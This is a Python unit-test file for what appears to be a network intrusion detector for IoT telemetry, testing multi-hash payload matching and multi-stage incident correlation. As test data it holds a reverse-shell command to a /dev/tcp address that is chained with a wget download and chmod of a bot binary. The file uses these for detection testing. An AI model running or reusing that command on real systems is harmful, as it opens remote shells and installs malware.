"""
Verification Suite: Confidence-Aware Multi-Hash (Layer 2) + Incident Chain Correlation (Layer 3).
"""
import os
import sys
import unittest

PROJECT_ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), ".."))
if PROJECT_ROOT not in sys.path:
    sys.path.insert(0, PROJECT_ROOT)

from src.detectors.layer2_pipeline import Layer2Pipeline
from src.controller.decision_engine import DecisionEngine


class TestMultiHashAndIncidentChain(unittest.TestCase):
    def _row(self, wid="WIN_MH", arp=0.0, mac=0, dns=0.0, ph=7.3):
        return {
            "window_id": wid, "pkt_rate": 50.0, "byte_rate": 10000.0, "avg_pkt_size": 200.0,
            "iat_mean_ms": 20.0, "iat_std_ms": 3.0, "pct_mqtt": 0.95, "pct_http": 0.05, "pct_coap": 0.0,
            "val_ph": ph, "val_tds": 420.0, "ph_delta": 0.0, "tds_delta": 0.0,
            "is_out_of_bounds": 0 if 6.5 <= ph <= 8.5 else 1, "process_deviation_score": 0.0,
            "cross_delay_ms": 4.0, "missing_sensor_flag": 0,
            "arp_pkt_rate": arp, "mac_ip_mismatch_count": mac, "dns_anomaly_rate": dns,
        }

    def test_short_payload_abstains_and_mutated_backdoor_matches(self):
        l2 = Layer2Pipeline(use_hgb=True)
        # 1. Tiny telemetry payload ("7.32") -> abstains (0 valid hashes, conf=0.0)
        res_short = l2.evaluate_window(self._row("W_SHORT"), source_id="192.168.0.49", payload_sample="7.32")
        mh_short = res_short["engine_b"]["multihash"]
        self.assertEqual(mh_short["valid_hashes"], 0)
        self.assertEqual(mh_short["hash_confidence"], 0.0)
        self.assertFalse(mh_short["is_match"])

        # 2. Mutated backdoor shell payload (>=50B, different IP/port) -> all 3 hashes valid & match!
        mutated = "/bin/sh -i >& /dev/tcp/192.168.0.99/5555 0>&1; wget http://192.168.0.99/bot.bin -O /tmp/b && chmod +x /tmp/b"
        res_mut = l2.evaluate_window(self._row("W_MUT"), source_id="192.168.0.49", payload_sample=mutated)
        mh_mut = res_mut["engine_b"]["multihash"]
        self.assertEqual(mh_mut["valid_hashes"], 3)
        self.assertEqual(mh_mut["hash_confidence"], 1.0)
        self.assertTrue(mh_mut["is_match"])
        print("\n[MULTI-HASH SHORT]", mh_short)
        print("[MULTI-HASH MUTATED]", mh_mut)

    def test_multi_stage_incident_chain_in_layer3(self):
        l2 = Layer2Pipeline(use_hgb=True)
        ctrl = DecisionEngine()
        src = "192.168.0.48"

        # Stage 1: L2 ARP/DNS MITM
        ev1 = l2.evaluate_window(self._row("W_CHAIN_1", arp=12.0, mac=1, dns=2.0), source_id=src, protocol="ARP")
        d1 = ctrl.decide(ev1)
        # Stage 2: Backdoor payload via Multi-Hash
        mutated = "/bin/sh -i >& /dev/tcp/192.168.0.99/5555 0>&1; wget http://192.168.0.99/bot.bin -O /tmp/b && chmod +x /tmp/b"
        ev2 = l2.evaluate_window(self._row("W_CHAIN_2"), source_id=src, protocol="MQTT", payload_sample=mutated)
        d2 = ctrl.decide(ev2)

        print("[INCIDENT CHAIN]", d2)
        self.assertTrue(d1["details"] is not None)
        self.assertEqual(d2["chain_length"], 2)
        self.assertTrue(d2["incident_chain_id"].startswith("CHAIN-vGW-1-"))


if __name__ == "__main__":
    unittest.main()
